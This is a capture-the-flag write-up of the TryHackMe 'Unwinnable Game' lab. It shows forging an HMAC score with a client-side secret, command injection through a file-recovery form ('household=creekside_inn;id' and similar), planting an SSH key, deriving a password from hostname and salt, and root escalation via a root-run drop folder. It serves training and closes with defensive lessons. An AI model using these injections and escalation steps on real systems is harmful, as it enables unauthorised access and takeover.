# SQ1: The Unwinnable Game

**Event:** TryHackMe Advent of Cyber 2026 — Side Quest: Cypher Creek
**Machine IP:** 10.67.152.203
**Ports:** 22 (SSH), 31337 (HTTP)

## Flag Summary

| # | Question | Flag |
|---|----------|------|
| 1 | Claim the prize the game always promised | `THM{***}` |
| 2 | Your first foothold on the machine | `THM{***}` |
| 3 | The relay left notes to itself | `THM{***}` |
| 4 | The same recipe, every time | `THM{***}` |
| 5 | Who really runs the relay | `THM{***}` |

---

## Phase 1: Recon

### Step 1: Nmap Scan

    nmap -sV -p- 10.67.152.203

**Result:**
- Port 22: OpenSSH 9.6p1 (publickey only)
- Port 31337: HTTP (Werkzeug/3.1.9 Python/3.12.3)

### Step 2: Web App Analysis

    curl http://10.67.152.203:31337/

Page shows a whack-a-mole style game — 3x3 grid, Yeti appears in random cells. Game logic in `/static/game.js`.

### Step 3: Download Static Files

    curl http://10.67.152.203:31337/static/game.js
    curl http://10.67.152.203:31337/static/sha256.js
    curl http://10.67.152.203:31337/static/style.css
    curl http://10.67.152.203:31337/static/vault.js

### Step 4: Analyze game.js — Find the Secret

    curl http://10.67.152.203:31337/static/game.js | grep -i "secret\|hmac"

**Key finding:**

    const SCORE_SECRET = "yeti-loves-round-numbers";

Game window time: `Math.max(1000 * Math.pow(0.75, round - 1), 10)` — drops to 10ms (unwinnable by human).

On game over: `submitScore(score)` → POST to `/api/score` with HMAC-SHA256 signature.

> **Key Insight:** The HMAC secret is **client-side** in game.js. We can forge a valid signature for any score without playing.

---

## Phase 2: Flag 1 — "Claim the Prize"

### Step 5: Forge HMAC Signature

    python3 -c "import hmac, hashlib; print(hmac.new(b'yeti-loves-round-numbers', b'100', hashlib.sha256).hexdigest())"

**Output:** `ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc9`

### Step 6: Submit Forged Score

    curl -s -c cookies.txt -X POST http://10.67.152.203:31337/api/score \
      -H "Content-Type: application/json" \
      -d '{"score": 100, "sig": "ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc9"}'

**Response:** `{"message":"That's... not supposed to happen.","ok":true,"won":true}`

### Step 7: Access Vault

    curl -s -b cookies.txt http://10.67.152.203:31337/vault

**Output (in HTML):**

    <h1>❄ Impossible. But here you are. ❄</h1>
    <p class="flag">THM{***}</p>

> ✅ **FLAG 1:** `THM{***}`

---

## Phase 3: Flag 2 — "First Foothold"

### Step 8: Discover Command Injection

Vault page has a "File Recovery" form → POST to `/api/recover` with `household` parameter.

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;id"

**Output:** `uid=1001(relay) gid=1001(relay) groups=1001(relay)`

> **Command injection confirmed** — running as relay user. The recover.sh script passes `$1` directly to shell without sanitization.

### Step 9: Enumerate Home Directory

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;ls -la /home/relay/"

**Output:**

    total 40
    drwxr-x--- 5 relay relay 4096 Nov  5 12:07 .
    drwxr-xr-x 5 root  root 4096 Sep 29 05:48 ..
    -rw------- 1 relay relay  164 Sep 29 06:41 .bash_history
    -rw-r--r-- 1 relay relay  220 Feb 25  2020 .bash_logout
    -rw-r--r-- 1 relay relay 3771 Feb 25  2020 .bashrc
    drwxrwxr-x 3 relay relay 4096 Sep 29 05:48 .cache
    -rw-r--r-- 1 relay relay  807 Feb 25  2020 .profile
    drwxrwxr-x 4 relay relay 4096 Nov  5 12:07 relay-app
    -rw-r----- 1 relay relay   35 Nov  5 12:07 user.txt
    drwxrwxr-x 5 relay relay 4096 Sep 29 05:48 venv

### Step 10: Read User Flag

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;cat /home/relay/user.txt"

**Output:** `THM{***}`

> ✅ **FLAG 2:** `THM{***}`

---

## Phase 4: Flag 3 — "The Relay Left Notes to Itself"

### Step 11: Read Bash History

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;cat /home/relay/.bash_history"

**Output:**

    whoami
    ls -al
    cd ..
    ls -al
    cat user.txt
    cd /opt
    ls -al
    cd cypher-stream
    ls -al
    python3 keygen.py
    cat flag_enum.txt
    cat keygen.py
    python3 keygen.py
    su operator
    exit

> **Key clues:** `/opt/cypher-stream/` contains `keygen.py` and `flag_enum.txt`. The relay used `su operator` for privilege escalation.

### Step 12: Read flag_enum.txt

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;cat /opt/cypher-stream/flag_enum.txt"

**Output:** `THM{***}`

> ✅ **FLAG 3:** `THM{***}`

---

## Phase 5: Flag 4 — "The Same Recipe, Every Time"

### Step 13: Read keygen.py

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;cat /opt/cypher-stream/keygen.py"

**Output:**

    #!/usr/bin/env python3
    """
    Cypher Stream relay. Operator key rotation utility.

    Internal tool. Regenerates the operator maintenance account's password
    whenever the relay is re-imaged, so we never ship the same password twice
    across deployments. Derives from the box's own hostname plus our fixed
    rotation salt. Deterministic, no state to lose, no secret to leak in
    a config file.

    Do not commit the salt anywhere public. (B.)
    """
    import hashlib
    import socket

    ROTATION_SALT = "ransommit-cypher-2026"

    def operator_password() -> str:
        hostname = socket.gethostname()
        digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
        return digest[:16]

    if __name__ == "__main__":
        print(operator_password())

### Step 14: Get Hostname

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;hostname"

**Output:** `tryhackme-2404`

### Step 15: Derive Operator Password

    python3 -c "import hashlib; print(hashlib.sha256(('tryhackme-2404' + 'ransommit-cypher-2026').encode()).hexdigest()[:16])"

**Output:** `88986b5ea2e6d9c5`

### Step 16: Verify on Target

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;python3 /opt/cypher-stream/keygen.py"

**Output:** `88986b5ea2e6d9c5` ✓ Matches

### Step 17: Generate SSH Key + Inject

    ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519 -N ""
    cat ~/.ssh/id_ed25519.pub

**Output:** `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAt2XSEwjgT+Qxrfgy/BeJf4op14qzJSHIz5SGn64oQs kali@kali`

Inject key via command injection (URL-encode `+` as `%2B`):

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;mkdir -p /home/relay/.ssh; echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAt2XSEwjgT%2BQxrfgy/BeJf4op14qzJSHIz5SGn64oQs' >> /home/relay/.ssh/authorized_keys; chmod 700 /home/relay/.ssh; chmod 600 /home/relay/.ssh/authorized_keys"

### Step 18: SSH Login

    ssh relay@10.67.152.203

**[Victim — relay@tryhackme-2404]:**

    Welcome to Ubuntu 24.04.1 LTS (GNU/Linux 6.8.0-1017-aws x86_64)
    relay@tryhackme-2404:~$

### Step 19: su operator + Read Flag

**[Victim — relay@tryhackme-2404]:**

    relay@tryhackme-2404:~$ su operator
    Password: 88986b5ea2e6d9c5

**[Victim — operator@tryhackme-2404]:**

    operator@tryhackme-2404:~$ ls
    README  maintenance  operator.txt

    operator@tryhackme-2404:~$ cat operator.txt
    THM{***}

> ✅ **FLAG 4:** `THM{***}`

---

## Phase 6: Flag 5 — "Who Really Runs the Relay"

### Step 20: Read relay-maintenance-runner.py

    curl -s -b cookies.txt -X POST http://10.67.152.203:31337/api/recover \
      -d "household=creekside_inn;cat /opt/cypher-stream/relay-maintenance-runner.py"

**Key logic:**

    """
    Relay maintenance runner.

    The operator account is not trusted with sudo. Anything operator needs
    done that requires root gets dropped in their maintenance directory
    instead and actioned on the next pass.
    """
    TASKS_DIR = "/home/operator/maintenance"
    OPERATOR_UID = pwd.getpwnam("operator").pw_uid

    def process_once():
        for name in os.listdir(TASKS_DIR):
            path = os.path.join(TASKS_DIR, name)
            st = os.lstat(path)
            if st.st_uid != OPERATOR_UID:
                continue
            time.sleep(2)
            subprocess.run(["/bin/bash", path], timeout=10)
            os.remove(path)

    if __name__ == "__main__":
        while True:
            process_once()
            time.sleep(3)

> **Root process** runs every 3 seconds, picks up operator-owned files from `/home/operator/maintenance/`, executes them **as root**, then deletes them.

### Step 21: Drop Payload

**[Victim — operator@tryhackme-2404]:**

    operator@tryhackme-2404:~$ echo 'cat /root/root.txt > /tmp/rf.txt' > /home/operator/maintenance/pwn.sh
    operator@tryhackme-2404:~$ chmod +x /home/operator/maintenance/pwn.sh
    chmod: cannot access '/home/operator/maintenance/pwn.sh': No such file or directory

> **Note:** File was already picked up and deleted by root maintenance runner within 2 seconds (before chmod ran). But the file was already readable (default 644), so root executed it successfully.

### Step 22: Wait + Read Flag

**[Victim — operator@tryhackme-2404]:**

    operator@tryhackme-2404:~$ sleep 10
    operator@tryhackme-2404:~$ cat /tmp/rf.txt
    THM{***}

> ✅ **FLAG 5:** `THM{***}`

---

## Attack Chain

    game.js → SCORE_SECRET exposed (client-side)
        ↓
    HMAC forge → /api/score → /vault → FLAG 1

    /api/recover → command injection (no sanitization)
        ↓
    RCE as relay → /home/relay/user.txt → FLAG 2

    .bash_history → /opt/cypher-stream/ path revealed
        ↓
    flag_enum.txt → FLAG 3

    keygen.py → deterministic password (hostname + salt)
        ↓
    SSH key injection → SSH as relay → su operator → operator.txt → FLAG 4

    relay-maintenance-runner.py (root, every 3s)
        ↓
    Drop script in /home/operator/maintenance/ → root exec → FLAG 5

---

## Key Lessons

| # | Lesson |
|---|--------|
| 1 | **Never trust client-side validation** — HMAC secret in browser JS = game over |
| 2 | **Parameter sanitization** — recover.sh passed user input directly to shell |
| 3 | **Bash history is gold** — relay's own commands revealed the entire attack path |
| 4 | **Deterministic secrets are predictable** — hostname + salt = same password every re-image |
| 5 | **Root-watched drop folders** — if a root process executes files from a user-writable directory, that's your privesc |

---

*THM Advent of Cyber 2026 | Side Quest: Cypher Creek | SQ1: The Unwinnable Game*   
